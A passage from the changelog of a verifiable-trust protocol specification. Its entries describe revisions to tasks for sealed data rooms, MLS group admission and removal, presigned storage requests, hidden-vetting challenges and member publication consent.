    first epoch sealed without them; absent means nothing was withdrawn
    cryptographically — an open room, or a withdrawn offer).
  - Producer (new): the administrator's surface SHOULD show what removal does
    and does not do on the room's tier, and the member's `validUntil`, before
    the request is signed and before any step-up gesture bound to it; SHOULD
    report the answer from `validUntil`/`epoch`; MUST NOT report any removal
    as ending access to what was already read.
  - New subsection *Why the answer carries no notice*.

  Why not a field: the statement is identical for every removal on a tier, so
  it carries nothing the caller cannot render from the specification, the
  tier, `validUntil` and `epoch`; as a field it would be server-chosen,
  unlocalised prose shown to an administrator as guidance; and it would
  arrive after the decision. The moment it matters is before the requester
  commits, when a bound step-up ties them to this one document — which is a
  producer obligation, not a response member. An implementation MAY still
  carry a statement under `ext`; a caller MUST NOT depend on one.

- **rooms/owner/group**: Add 0.2 — a repeated admission is answered with its Welcome, not alreadyMember (#795)

`rooms/owner/group/add/0.1` item 6 settles a pending admission at the next
  request, which keeps the room and the owner's group in step across a lost
  host reply. But the next request is, in the case that matters, the same
  request again: the caller lost the answer and retries. 0.1 settled the
  pending admission, found `member` already in the group, and refused the
  retry `alreadyMember`. The Welcome — the only way the newcomer can join —
  was returned to nobody. The same happens when the recipient applied the
  admission and its own reply to its caller was lost. `vtc/rooms/offers/accept`
  already promises its callers that retrying is safe; under 0.1 it was not.

  add 0.2:
  - Item 8 (new): the recipient keeps, with the group state, the last
    admission it applied for the room — `member`, the KeyPackage's
    `KeyPackageRef` (RFC 9420 §5.2), epoch, Welcome and ratchet tree — until
    its next advance of the room or 24 hours, whichever comes first. A request
    naming the same room, the same `member` (string-equal) and a KeyPackage of
    the same `KeyPackageRef` is answered, once item 1 and the authorization
    checks pass, with that admission's epoch, Welcome and tree; the recipient
    does not advance the room, contact the host, change its group or build a
    fresh Welcome. Anything else for a member with a leaf is `alreadyMember`.
  - Item 6 hands over to item 8 when the pending admission it applies is the
    one the request repeats.
  - New section *Repeating an admission*: why re-serving is safe (the Welcome
    is HPKE-sealed to the KeyPackage's init key and addressed by its
    KeyPackageRef, RFC 9420 §12.4.3.1; the joiner discards the private half on
    use or expiry, so a late copy opens nothing), why the match is exact (equal
    KeyPackageRefs mean byte-identical KeyPackages, hence the same init key; a
    different KeyPackage for the same member would be a second leaf), and why
    retention is short.
  - `alreadyMember` and `hostUnreachable` meanings updated; retention and
    exposure rationales say what is kept. No code added; payload and response
    schemas unchanged.

  vtc/rooms/offers/accept/0.1, in place: "Repeating an accept" now points at
  group/add 0.2 items 6 and 8, says the community repeats its own request to
  its VTA unchanged, and that the community's VTA serves group/add at 0.2 or
  later. Prose only; its wire is unchanged, and it now describes what its own
  existing retry promise requires (SPEC §5.2 editorial, as #783).

- **vtc/vetting/vetters/pcs-root**: A member may recover a lost enrolment answer within the same label (#791)

pcs-root/0.1 refused every second enrolment under a label as
  alreadyEnrolled. That is right for counting, but it made a lost answer
  unrecoverable for the rest of the label: if the community issued and the
  answer never reached the vetter in a form it could open (late arrival, a
  client restart losing the blinding state, a transport drop), the vetter
  held no credential and was locked out of hidden vetting until the next
  vetter/<YYYY-MM> label. This happened in a live run.

  vtc/vetting/vetters/pcs-root/0.1 (draft, in place per SPEC §5.2), new
  "Recovering a lost answer" section under Authorization:
  - A community MAY answer a second request under a label the member is
    enrolled in with a fresh issuance over the new blinded request, when its
    `id` is the one recorded for the member. Every first-enrolment check still
    applies (live grant, proof, issuedAt, wrongLabel, badRequest).
  - It MUST NOT re-issue unless its suite binds the blinded request to the
    secret `id` is derived from, so every credential under one `id` yields
    the same tags. That binding is what stops a re-issue counting as a second
    vetter; without it the community refuses with alreadyEnrolled.
  - A different `id` is still identifierRebound. No second enrolment is
    recorded. Re-issues SHOULD be bounded per member per label, refused beyond
    the bound with alreadyEnrolled, and audited.
  - What this gives up is "exactly one credential object per member per
    label", not "each member counted once". Distinctness is by tag.
  - Client note: re-run vta/pcs/root-request for the label (it replaces the
    blinding state and keeps the key, so the `id`), send, and pass the answer
    to vta/pcs/root-accept. alreadyEnrolled now means the community does not
    re-issue, or no longer will for this label.

  The alreadyEnrolled meaning, the proof rationale and the "record only after
  signing" note say the same. hidden/publish/0.1's pointer to pcs-root no
  longer says a second enrolment is impossible. Bindings regenerated.

  The issue's alternative, an administrator task to clear an enrolment, is
  not taken: re-issuance under the same `id` recovers without an operator
  and without a record of the member's enrolment being erased.

- **vtc/join-requests**: Submit and supplement say why a hidden-vetting challenge was refused (#790)

A hidden-vetting proof is bound to a single-use challenge issued over
  vtc/vetting/pcs-challenge, and the community spends that challenge when it
  counts the proof. Neither vtc/join-requests/submit nor
  vtc/join-requests/supplement declared a code for a refused challenge, so
  implementations fell back to malformedRequest. An applicant could not tell
  an expired challenge from a spent one, or either from a client bug.

  submit/0.2, submit/0.3 and supplement/0.1 (draft, in place per SPEC §5.2)
  each declare four codes under the task's own name, none retryable:
  - challengeNotIssued: no challenge held for the applicant's DID;
  - challengeAlreadyUsed: spent by an earlier submission or supplement;
  - challengeExpired: past expiresAt, details MAY carry expiredAt (the
    details schema does not close the object, so an implementation's own
    markers still validate);
  - challengeMismatch: bound to a value other than the open challenge,
    which this attempt spends.

  A new "Hidden-vetting challenge" section in each says where the proof
  travels (extensions.hiddenVetting), that counting it spends the open
  challenge whether or not the applicant is then admitted, that the message
  never echoes the challenge value, that the value is discarded on use, and
  that a value-free spent marker MAY be kept until expiry so a repeat attempt
  is told challengeAlreadyUsed rather than challengeNotIssued. Recovery is a
  new challenge and a new proof. submit/0.3 adds that a producer SHOULD name
  its criterion on a hidden-vetting submission. supplement/0.1's
  `extensions` is no longer described as wholly uninterpreted, and
  pcs-challenge/0.1's Retention permits the spent marker and points at the
  codes.

  The issue's note about several hidden-vetting criteria spending one
  challenge is moot: vtc/vetting/hidden/publish refuses a second criterion
  (otherCriterion, #734). Bindings regenerated (Rust ERROR_CODES).

- **vtc/members/update**: PublishConsent may be withdrawn by an administrator, never granted — consentGrantForbidden (#789)

A member's consent to trust-registry publication is the member's own
  privacy decision, given with `registryConsent` on vtc/join-requests/submit.
  update/0.1 listed `publishConsent` among the fields an administrator may
  change with no direction, so an administrator could raise it and publish
  someone who said no.

  vtc/members/update/0.1 (draft, in place per SPEC §5.2):
  - `publishConsent` MAY lower consent (true -> false, e.g. a takedown) and
    MAY restate the current value. It MUST NOT raise it: consent becomes true
    only through the member's own registryConsent on a join submit, including
    a rejoin, which writes a fresh member record.
  - New error vtc/members/update:consentGrantForbidden (not retryable),
    checked after notFound and adminRoleForbidden. A refused raise rejects the
    whole update; no other field in the request is applied.
  - A withdrawal: the community SHOULD remove the member's published registry
    record at its next sync, and MUST NOT publish the member again until the
    member consents anew.
  - Security & Privacy says why consent runs one way. Bindings regenerated.

## 0.26.11 — 2026-10-16


### Specifications

- **rooms/keys**: Act 0.2 — the member is the subject, and a document that names no room names its member (#787)

`rooms/keys/act/0.1` declared `subjectPath: /document/payload/roomId` and
  resolved the member to act as "among the members of the document's room".
  Three types in its own table carry no `roomId` — `rooms/blobs/chunk/0.1`
  (`downloadId`, `index`) and `rooms/blobs/upload/{commit,abort}/0.2`
  (`uploadId`) — and for them 0.1 defined neither the subject nor how the
  recipient finds the document's room, while a producer MAY omit `issuer`.
  A conforming request could leave the recipient nothing to resolve the
  member from.

  act 0.2:
  - The table: these types carry no `roomId`; the member is the document's
    `issuer`, which the producer MUST set to the member whose request
    opened the transfer.
  - Producer item 2: `issuer` MUST be set for a type that names no room
    (MAY → MUST for those types; unchanged otherwise).
  - Recipient item 2a: for a type that names no room, act as `issuer` if it
    is a member the recipient holds keys for and the caller may act as;
    otherwise `issuerNotPrincipal`; `issuer` absent is `principalAmbiguous`.
    The recipient MUST NOT pick a member for the caller (not its only one,
    not one inferred from the transfer identifier).
  - `subjectPath` moves to `/document/issuer`. The subject is the party
    whose authority the task exercises (`actsAsSubject: true`) — the
    member, whose key signs — which is the question a delegated-execution
    policy point asks of `subjectPath` ("does the executing agent speak
    for this subject?") and exactly what Recipient item 2 decides. The room
    is the resource the completed document addresses, not a party the caller
    speaks for, and three of the table's types do not name one. Where
    `issuer` is absent (a room-naming type, one candidate member) the
    subject is the member item 2 resolves, and a recipient evaluating
    policy or audit against the subject MUST use it and MUST NOT treat the
    unresolved pointer as "no subject".
  - `principalAmbiguous` / `issuerNotPrincipal` meanings cover the
    room-less case. No code added; payload and response schemas unchanged
    except the `issuer` description.
  - Examples: a direct upload's commit completed as the member; a chunk
    refused `principalAmbiguous`. Invalid example: a non-DID `issuer`.

- **rooms/keys**: File-key and open 0.2 — unknownEpoch says `removed` when catching up cannot help (#786)

`rooms/keys/file-key/0.1` gave `unknownEpoch` two reasons in a closed
  details schema — `notDelivered` and `beyondChain` — and defined
  `notDelivered` as "E is later than any epoch it holds". A removal leaves
  the oracle's group where it was, so a file sealed after the oracle's
  principal was removed matches that definition too. The oracle could only
  say `notDelivered`, telling the caller to catch up with the room's
  commits, and no commit will ever make that epoch derivable for a removed
  member: a caller following the reason retried forever.
  `rooms/keys/open/0.1` declared `unknownEpoch` with no details schema at
  all, so a caller could not tell the two cases apart there either, and an
  implementation already sends an undeclared `reason: removed`.

  file-key 0.2:
  - `unknownEpoch.details.reason` gains `removed`, and `details` gains
    `removedAtEpoch` (integer, minimum 1).
  - Oracle item 4: `removed`, with `removedAtEpoch`, when a commit the
    oracle processed removed its principal from the room's group at
    `removedAtEpoch` and E is at or after it — no later commit will make E
    derivable, so the caller MUST NOT be told to catch up. It takes
    precedence: an oracle that knows of such a removal MUST NOT answer
    `notDelivered` for an E at or after it.
  - Caller: acts on `details.reason`, never on the message; after `removed`
    it MUST NOT retry after catching up.
  - A `removed` refusal example, a Security & Privacy sentence, and a
    "What changed from 0.1" section.

  open 0.2 declares the same three reasons and the same details schema for
  `rooms/keys/open:unknownEpoch`, with the same conformance text
  (`beyondChain` for an epoch earlier than the oracle's current one that its
  retained chain does not reach).

## 0.26.10 — 2026-10-16


### Added

- **vtc/members**: Admit and make-membership — direct admission by an administrator, decided by the community's admission policy (#784)

Two new draft tasks for admitting a member without a join request, as one
  governed ceremony:

  - vtc/members/admit/0.1 ("Add a member"): a DID with no access-control
    entry (or only an `application` entry) is admitted at a community role the
    administrator names. The community writes the entry, the member record and
    a revocation slot and issues the VMC and role VAC, as a completed join
    would. A former member (removed record, no entry) is re-admitted and
    reported `returning`.
  - vtc/members/make-membership/0.1 ("Make this a membership"): an existing
    live entry with no member record (typically the bootstrap administrator)
    gets the member record and credentials at the role it already holds; the
    entry itself is not changed.

  The rules no policy can change:
  - the requester holds `vtc.members.manage` (permissionDenied);
  - a role other than `member` takes `vtc.roles.assign`, and the entry it
    seats is bounded by the requester's own;
  - `admin`, `application` and any role conferring authority-conferring
    capabilities are never seated (`roleNotPermitted`);
  - make-membership refuses an `application` entry, an expired or suspended
    entry, a live membership and a removed record.

  The community's admission policy then admits, refers (parked in the action
  list, answered with trust-task-next-step, approved only by another holder of
  `vtc.members.manage` who is neither requester nor subject, every check
  re-run at execution, exactly once) or refuses (`deniedByPolicy`). Step-up
  and consent are described as the model the tasks are designed for, not
  required (SPEC §7.3 item 13).

  Both answer with the same AdmittedMembership (subject, role, label?,
  status, returning, approval policyAllowed|approved|waived,
  statusListIndex, vmc, roleVac), shared in vtc/_shared/0.1/admission.

  The wire shape and codes are those of the Verifiable Trust Infrastructure
  implementation (vtc-service), which bound the tasks ahead of this
  specification with local types; generated types replace them.

  Bindings regenerated (Rust, TS, Go, Dart).



### Specifications

- **external**: Credentials/issue 0.3 — details.maxOperations is a guaranteed-to-fit count, clarified in place (#783)

0.3 said `details.maxOperations` on `responseTooLarge` was "how many of the
  batch's operations, taken in order, would fit", which left open whether a
  consumer may rely on it or must treat it as a hint.

  It is a guarantee, and now says so:

  - Producer (Conformance item 7): a custodian that gives `maxOperations`
    MUST give a count k such that the same request, with `presign.requests`
    cut to its first k operations (and `uploadId` left out if none of them
    needs one, as item 4 requires), is answered within the bound on
    `sealedCredential`, the account and binding as they were at the refusal.
    It MAY be conservative — a sealed bundle's length varies with its
    ciphertext's randomness, so a count computed from an upper bound on the
    sealed length is sometimes lower than the most that would fit. It MUST
    NOT give a count it has not established fits; it omits the member when it
    cannot compute one or when not even one operation fits. The count speaks
    for those operations in that order only.
  - Consumer (item 5): SHOULD split by it (else in half); the first part fits,
    the rest carries no promise, and the consumer MUST handle another
    `responseTooLarge` on any part or any other batch by splitting again. It
    MUST NOT treat the count as a size that fits other operations. A single
    operation refused this way cannot be split and SHOULD NOT be retried.
  - The `responseTooLarge` meaning, the "What changed from 0.2" list and the
    refusal example say the same.

## 0.26.9 — 2026-10-15


### Specifications

- **external**: Credentials/issue 0.3 — at most 64 presigned requests per batch, responseTooLarge when the sealed answer would exceed its bound (#781)

0.2 let a presign batch hold 128 operations and bounded the response's
  sealedCredential at 262144 characters, on the estimate that 128 presigned
  requests are about 128 KiB of cleartext and a third more once armored.
  That estimate does not hold: a sealed-transfer bundle's overhead depends
  on how its cleartext is encoded inside the seal and can be several times
  the cleartext, and objectKey and uploadId may each be 1024 characters, so
  a long key or upload id lengthens every URL in the set. A batch of 128
  could produce an answer the schema forbids, and 0.2 said nothing about
  what a custodian does then.

  external/credentials/issue 0.3 (draft; a narrowed constraint, so a new
  MINOR per SPEC §5.2):
  - PresignBatch.requests maxItems 128 -> 64; every prose 128 for this task
    updated (summary, Direct uploads, Definitions, examples, Security).
  - New error external/credentials/issue:responseTooLarge: a custodian whose
    sealed answer to a valid batch would exceed the sealedCredential bound
    refuses it — never truncates the set, never answers over the bound —
    with optional details.maxOperations; the caller SHOULD split and ask
    again. It is a new conformance item 7, after the batch, ceiling and TTL
    checks and before the rate check; a refused batch does not count
    against the binding's rate. The custodian learns the size by presigning
    and sealing (no provider contact), so noKeyAgreement precedes it, and a
    set built and refused is discarded unreturned and unlogged.
  - The maxDocumentBytes rationale is corrected; sealedCredential stays at
    262144 and maxDocumentBytes at 65536 / 294912, which still hold a bundle
    at its bound plus the echoed batch, envelope and proof.

  Why cap rather than raise the bound: presigned requests are bearer
  authority until they expire (five minutes at most for direct-upload
  targets), so presigning more than can be used before expiry only widens
  exposure; 64 parts of S3's 5 MiB minimum is 320 MiB per batch, and larger
  uploads use larger parts or ask again; a larger answer must cross
  mediators, DIDComm envelopes whose nesting multiplies base64 expansion,
  and memory-constrained custodians and hosts.

  Invalid examples: a 65-operation batch (request) and a response echoing
  65 operations. external/_shared/0.1 already names PresignedRequestSet for
  "0.2 and later" and keeps its own 128 bound for 0.2, so it is unchanged.
  rooms/blobs/upload/begin/0.2's 128 part targets per answer stays true: a
  host fills such an answer with two issuances. Bindings regenerated.

## 0.26.8 — 2026-10-15


### Added

- **vta/witness**: The client carries the witness messages — vta/witness/{open,present,accept} replace vta/witness/request (#779)

vta/witness/request/0.1 (#777) had the VTA make both round trips to the
  witness itself, as the principal's relationship DID. It cannot: a witness
  checks that the transport-proven sender of each document is its issuer and
  replies to that sender, and the relationship DID's one mediator connection
  belongs to whoever holds the relationship, normally the client. So the
  client carries the messages and the VTA builds, signs and verifies, in
  three steps:

  - vta/witness/open/0.1: checks key custody, the credentials and the member
    link up front, opens a session record, and returns the witness/session
    document signed as relationshipDid for the client to send.
  - vta/witness/present/0.1: takes the witness's session #response verbatim,
    checks it is the witness's for this session, builds the relationship
    presentation (and the member presentation) bound to its challenge and
    domain, and returns the signed witness/session/submit document.
  - vta/witness/accept/0.1: takes the submit #response verbatim, verifies the
    VWC as #777 did, stores it with its evidence, and answers as #777 did.

  The record is keyed by the session id within the caller's contexts,
  expires, holds no presentation or challenge, and moves opened -> presented
  -> accepted. Every handed-back document is checked against it (type,
  issuer = the witness, recipient = relationshipDid, threadId, the witness's
  proof) before it is read, so nothing from another session can be spliced
  in. Each step is safe to repeat: open's duplicate is inert, present's
  duplicates are spent by the witness's single-use challenge, and accept
  answers the same outcome again without storing twice.

  Shared rules are in vta/_shared/0.5/CONVENTIONS.md and the shared shapes
  (SessionId, CarriedDocument) in witness-party.schema.json. The
  witnessRequest capability now covers the three tasks.

  vta/witness/request/0.1 is published (release #778), so it is not edited:
  it is retired in place, supersededBy vta/witness/open/0.1, with a status
  note naming its successors, why it cannot be implemented, and that no
  implementation shipped it.

## 0.26.7 — 2026-10-15


### Added

- **vta/witness**: Vta/witness/request — the VTA runs a witnessed session for its principal's relationship (#777)

A Verifiable Witness Credential is issued to the participating party of a
  witness/session, who presents its relationship credential bound to the
  session's challenge. A principal whose keys and credentials live in a VTA
  cannot do that from a client that holds neither. This adds
  vta/witness/request/0.1: the client names a witness, the relationship
  (relationshipDid, counterpartyDid, the enclosing thread) and credentials by
  vault handle; the VTA opens the session as the relationship DID, builds and
  signs the presentation itself, submits, verifies the VWC as a verifier of
  the evidence would (issuer = session recipient = response signer,
  taskContext/taskDigest over the session document as sent, subject and
  object digest, vwcDigestMultibase), and stores it in the credential vault
  with its evidence — the session document as sent and the submit #response
  as received. It answers with the vault handle, the digest and the two
  evidence documents (which carry the VWC); never a key, a presentation or
  the challenge.

  Membership evidence is optional. A VMC naming the relationship DID rides
  in the relationship presentation; one naming a member DID needs an
  explicit memberDid, and the VTA builds a second presentation by that DID
  bound to the same session. witness/session/submit/0.1 has no member for
  it, so its carriage is the witness's own (SPEC 4.5.1 leaves an ext
  namespace's semantics to its controller); the OpenVTC carriage is cited
  non-normatively.

  Authorization is standing over every context the task touches, expressed
  as the new witnessRequest capability (witness-request in device/_shared
  0.1), which is not sign and is not satisfied by sign. Errors: notFound,
  credentialMismatch, noMatchingProtocol, witnessUnreachable (retryable),
  witnessRefused, challengeMismatch, presentationInvalid (the witness's own
  code and message in details), vwcInvalid.

## 0.26.6 — 2026-10-15


### Specifications

- **external**: Credentials/issue 0.2 — batched presigned requests with signed length and checksum, multipart and head, for direct uploads (#775)

rooms/blobs/upload/begin/0.2 lets a host answer with direct-to-storage
  targets whose PUT binds each part's exact length and SHA-256 (item 17),
  and commit/0.2 has the host verify the object at storage and complete a
  multipart upload before recording (item 3). A host that holds no storage
  credential asks its custodian for each request through
  external/credentials/issue on an s3-static-presign account, and 0.1 can
  express none of it: one GET/PUT/DELETE per issuance, no signed headers,
  no multipart operations, no HEAD.

  external/credentials/issue 0.2:
  - the payload takes either `scope` (session and token models, as 0.1)
    or `presign` (s3-static-presign only): one object, at most one
    multipart upload of it, up to 128 operations — put, get, head, delete,
    create-multipart, upload-part, list-parts, complete-multipart,
    abort-multipart;
  - the custodian signs Content-Length and x-amz-checksum-sha256 into put
    and upload-part, uploadId/partNumber into the query,
    x-amz-checksum-algorithm into create-multipart, x-amz-mp-object-size
    into complete-multipart, x-amz-checksum-mode into head, so storage is
    the enforcer;
  - every operation is presigned, none performed: issuance keeps needing
    no egress, and verifying the object stays the host's duty;
  - the binding ceiling is unchanged: each operation is authorized by
    put / get / delete (multipart writes by put, head by get, abort by
    delete), so no account record or other task changes shape;
  - a batch counts once against the binding's rate;
  - new errors requestShapeMismatch and invalidBatch; the sealed cleartext
    for presign is a PresignedRequestSet; the response's bundle is bounded
    at 256 KiB, maxDocumentBytes declared.

  external/_shared/0.1 gains PresignOperation and PresignedRequestSet
  (additive); CONVENTIONS §6 names the new cleartext. Bindings regenerated.
  rooms/blobs/upload/{begin,commit}/0.2 do not name
  external/credentials/issue, so they are unchanged.

## 0.26.5 — 2026-10-15


### Added

- **rooms**: Rooms/owner/group/renew renews a sealed room; rooms/keys/act refuses a sealed room's mint (#773)

A sealed room (`attributed` / `private`) had no correct way to renew, and
  one way to brick itself that looked like a renewal.

  - rooms/epoch/mint advances a host without a commit (a host MUST), and on a
    sealed room the room epoch is the MLS group epoch + 1. rooms/keys/act/0.1
    completes a mint for a member's client, which holds no group key and so
    sends no commit: the host moves to N+1, every member's key holder stays at
    N, every write is refused as sealed under a superseded epoch, and the
    owner's next rooms/owner/group/{add,remove} fails epochConflict.
  - Only membership changes advanced a sealed room's epoch, so a room whose
    membership was stable lapsed after its epoch lifetime with no remedy.

  rooms/owner/group/renew/0.1 (new, Owner -> KeyHolder): the sibling of
  group/{create,add,remove}. The key holder advances the group with a commit
  that changes no membership (self-update or empty commit), builds the epoch
  link, retains the pending advance durably before sending (at most one per
  room, shared with add/remove), mints at the host with the commit, the link
  and the owner's admin presentation, applies only on acceptance, discards on
  refusal, keeps on an unknown outcome and settles via rooms/info. Errors:
  noGroup, noAuthority, epochConflict (details.hostEpoch), hostUnreachable,
  hostRefused.

  rooms/keys/act/0.1 (draft, edited in place): recipient item 9 refuses a
  rooms/epoch/mint for a room it holds group state for, for any member it
  serves, with the new rooms/keys/act:sealedRoomMint naming
  rooms/owner/group/renew; producer item 4 says not to ask. Open rooms keep
  renewing through act. The wire shape is unchanged; a draft MAY change
  without a version bump (SPEC §5.2/§5.3), and a 0.2 would leave 0.1
  permitting the defect it exists to close.

## 0.26.4 — 2026-10-15


### Added

- **rooms**: Act as the member's persona — rooms/keys/act, seal 0.2, direct-to-storage blob transfer (#771)

A member of a data room is the DID the room admitted — usually a persona
  their key holder (VTA) holds for them — but the member's own client (CLI,
  extension, phone) holds none of that DID's keys. Until now it could reach a
  host only through rooms/keys/present, which grants the leaf to the caller,
  and then signed with its own key: the host recorded the client's did:key as
  the actor and, on an attributed room, as the author of every record.

  - rooms/keys/act/0.1 (new): the client builds a host-bound room request
    without presentation or proof; the key holder completes it as the member
    (the member's own authority narrowed to the one action a closed table
    fixes per type, granted to the member; issuer = member; the member's
    authentication proof) and returns it for the client to send. Refused to
    delegates, which keep using rooms/keys/present.
  - rooms/keys/seal/0.2: optional signAsPrincipal — the key holder signs the
    SealedRecordBody as its author (a member the caller acts as) before
    sealing, so the record is attributed to the member.
  - rooms/blobs/upload/{begin,chunk,commit,abort}/0.2 and rooms/blobs/get/0.2:
    two transfer modes. Direct: the host authorizes and reserves as before,
    then issues per-part presigned PUTs (one object, one method, exact length
    and SHA-256 as signed headers, <= 5 min), verifies the object at storage
    before commit records it, and serves reads with a presigned GET. Proxied:
    bytes through the host as chunk documents signed by a single-use upload
    key the begin names, so file bytes never pass through the key holder.
    A host SHOULD NOT offer direct transfer on a private room unless its
    policy allows; the response always names the mode.
  - In place (drafts, wire unchanged): rooms/keys/{read,browse,backfill}
    present as the principal and never let the key holder's own identifier
    reach the host; rooms/keys/welcome and rooms/keys/open keep one group
    state per member per room.
  - rooms/_shared/0.1/blobs: TransferMode, PartPlan, TransferTarget (additive).

## 0.26.3 — 2026-10-14


### Documentation

- **vtc/rooms/community/members/remove**: Link rooms/owner/group/remove (#769)

#768 named the task in prose only, because it was not yet on main and the build
  refuses links to missing specifications. #767 has since merged.

## 0.26.2 — 2026-10-14


### Added

- **vtc**: Community-owned rooms and member offers — vtc/rooms/community/* and vtc/rooms/offers/* (#768)

A community hosts rooms its members own, and can now own rooms itself — the
  board's papers, a working group's drafts, a members' library — run from its
  console. Design: verifiable-trust-infrastructure docs/05-design-notes/
  data-rooms-files.md §8.4.

  The community is the owner, and its own VTA is the key holder: the VTA mints
  the room's DID, signs its credentials and holds the community's place in a
  sealed room's group, through the same rooms/owner/* and rooms/keys/* tasks any
  owner's key holder serves. The community holds no room key and no group
  secret.

  Administrators, holding the new vtc.rooms.manage (the owner's authority,
  distinct from hosting's vtc.rooms.admin):
  - vtc/rooms/community/create — the VTA mints, founds the group, issues the
    community's own admin authority; the room is stored only after every
    remote step, so a failure leaves no room behind.
  - vtc/rooms/community/{list,get} — the owner's view, with counts and when the
    community's own authority lapses.
  - vtc/rooms/community/members/{add,remove,list} — add has the VTA issue the
    invitation, membership and authority credentials (never admin) and keeps
    them as an offer; remove advances a sealed room's epoch through the owner's
    group removal and says what removal does not do (no recall; an authority
    credential is honoured until it expires, so open rooms want short expiries).
    members/list is paged and separate from get, because a community library
    can admit the whole community.

  Members, on their own DID (pull-shaped admission: a member's VTA has no
  inbound address):
  - vtc/rooms/offers/list — the caller's offers and the credentials to store with
    their own key holder; never anyone else's.
  - vtc/rooms/offers/accept — on a sealed tier, a KeyPackage in and the Welcome
    out, after the VTA adds the member. A repeat with the same KeyPackage gets the
    same Welcome; an unknown outcome is admissionPending, retried safely because
    the VTA settles a pending admission first.

  Only active members of the community are admitted to its rooms. Step-up and
  consent are described as the intended model, not declared (SPEC §7.3 item 13).
  The owner's record of whom it admitted lives apart from anything the host path
  reads, so invariant I5 and portability hold.

  New shared schema vtc/_shared/0.1/community-room.schema.json. Additive for the
  generated types: new modules only.



### Specifications

- **rooms,vtc**: Rooms/owner/group/remove, and a `rooms` topic on the console's live events (vtc/admin/events 0.2) (#767)

rooms/owner/group/remove/0.1 — the last of the owner's group tasks
  (data-rooms-files.md §11). Removal is an epoch advance and nothing else is:
  the key holder drops the member's leaf and advances the room at its host
  with the link and commit, under the caller's `admin` authority. Same
  remote-first rules as group/add as corrected in #766: the advanced state is
  kept durably before the host is contacted, applied only once the host
  accepts, discarded only on a refusal, kept on an unknown outcome and settled
  by the next request through rooms/info. At most one pending advance per room,
  admission or removal. Refuses `ownLeaf` (an owner leaving hands the room on
  with rooms/owner/transfer). States what removal does not do: no recall of
  what was read, and the authority credential is a separate thing.

  vtc/admin/events {_shared,subscribe,event} 0.2 — the topic set is closed per
  version ("a topic not listed here is a new MINOR version of this
  component"), so the `rooms` topic is a new version rather than an `ext`
  member. `rooms` prompts vtc/rooms/list, vtc/rooms/usage and
  vtc/storage/configs/list, goes to holders of vtc.rooms.admin, carries no
  count, and is hinted when a room is registered or removed or changes
  lifecycle state, when a room's usage or a storage config's held bytes
  crosses 80, 95 or 100 percent of a limit or capacity in either direction,
  and when a storage config is created, changed or changes state — naming
  none of them (data-rooms-files.md §6.3 alerts). subscribe 0.2 allows up to
  seven topics. 0.1 is unchanged; a community serving both answers each at its
  own version.

  Additive for the generated types: new modules; the TypeScript 0.1 modules
  keep exporting `Topic` (the generator now disambiguates the two shared
  definitions internally).

- **rooms**: Group/add keeps a pending admission on an unknown outcome; details schemas for group codes (#766)

Corrections to rooms/owner/group/{create,add}/0.1 (drafts, #763), found
  implementing them in the VTA:

  - add, item 5: discard the pending admission only on a refusal. An
    unreachable or silent host is an unknown outcome — it may have accepted —
    and discarding then would leave the owner an epoch behind their own room.
    The pending admission is kept for item 6; hostUnreachable's meaning says so
    instead of "nothing was changed".
  - add, items 2-3: what is kept is the advanced group state with the link,
    commit and Welcome, beside the group the recipient holds, since a
    committer cannot process its own commit later.
  - add, item 6: the host's epoch is read with rooms/info under the caller's
    read authority, from the host the admission was sent to; a host at neither
    epoch has moved on, so discard and refuse epochConflict.
  - detailsSchema for create's alreadyExists (epoch) and add's epochConflict
    (hostEpoch), which the text already promised.
  - create, item 1: the gates on naming the key are issue-membership's, but
    nothing is signed, so a signing quota is not consumed or consulted.

- **rooms**: Rooms/owner/group/{create,add} — the owner's agent founds and grows a sealed room's group; register signs as the owner (#763)

* spec(rooms): rooms/owner/group/{create,add} — the owner's agent founds and grows a sealed room's group; register signs as the owner

  A sealed room (`attributed`, `private`) cannot be written to until its MLS
  group exists, and every member reaches the group by a Welcome — except the
  owner, whom nobody can welcome. The member half is specified
  (`rooms/keys/{key-package,welcome,commit}`); the owner half was not, so no
  surface could found a sealed room or admit anyone to one.

  - `rooms/owner/group/create/0.1`: the owner's key holder forms the room's
    group with the owner as its only leaf, at room epoch 1 (the epoch a host
    records at registration). Entitlement: control of the room's signing key,
    as for issuing its credentials. Refuses `alreadyExists` rather than
    replacing a group whose key schedule sealed records depend on.
  - `rooms/owner/group/add/0.1`: the key holder admits a member's KeyPackage,
    advances the room at its host with `rooms/epoch/mint` (link and commit
    included, the caller's `admin` authority presented), and returns the
    Welcome for the caller to deliver with `rooms/keys/welcome` — never
    through the host. Remote first: the pending commit is kept durably, sent,
    and applied only once the host accepts, and reconciled against the host's
    epoch after a crash, since a key holder cannot process its own commit
    from the wire.
  - `rooms/owner/register/0.1` (draft, clarified in place): the key holder
    sends `rooms/create` with `ownerDid` as its issuer, signed with a key of
    that DID it holds, and never as itself; it refuses with `permissionDenied`
    before contacting the host when it holds none. `rooms/create` names the
    Owner as issuer, and a host running a creation policy (a community
    admitting rooms for its members) checks the party asking is the owner it
    names — a registration issued by the agent in another party's name is one
    no host can tell from registering rooms in a stranger's name. No schema
    change beyond the `ownerDid` description.

  Additive for the generated types: two new modules, no change to an
  existing type.

## 0.26.1 — 2026-10-14


### Added

- **vtc**: Verifier identities list — the OpenID4VP verifier's state for administrators (#761)

vtc/oid4vp/identities/list/0.1 lets a community's configuration
  administrator read the OpenID4VP verifier identities the community presents
  to swiyu and EUDI wallets, and what stops each from serving one.

  A verifier identity is installed out of band — a DID registered with an
  ecosystem, an access certificate from a registrar, trust statements from a
  registry — and each part expires on its own schedule. A wallet that refuses
  a request object tells the community nothing. Per identity the response
  gives the client identifier wallets see, the DID and signing method, where
  the key is held (cached, or kept by the community's agent), the access
  certificate's subject, issuer and validity, each verifier_info attestation
  with its expiry, whether it is the default, and whether a session could be
  opened on it now. Problems use a fixed vocabulary with error/warning
  severity: invalid key custody, no loaded signer, no link to the agent, a
  missing, not-yet-valid, expired or expiring certificate, a missing identity
  trust statement, an expired or expiring statement; and, community-wide, a
  default identity that is not installed, or no https public URL.

  The response never carries key material, nor the identifier under which the
  agent holds a key.

## 0.26.0 — 2026-10-13


### Specifications

- **vtc**: A vta-account storage config names the account's context as well as its identifier (#758)

`StorageAuth`'s `vta-account` variant named only `account`, but a VTA names an
  external account by the context that owns it and its identifier there: the
  `external/credentials/issue` task the community sends requires both. A
  community could only fill the gap from something outside the config, which
  makes a config mean something only on the host that stored it, confines every
  account a community uses to one context, and leaves each implementation to
  fill the gap its own way.

  `vta-account` now requires `context` (`ExternalAccountContextId`, the issue
  task's `AccountContextId` form), and `CredentialState` carries it beside
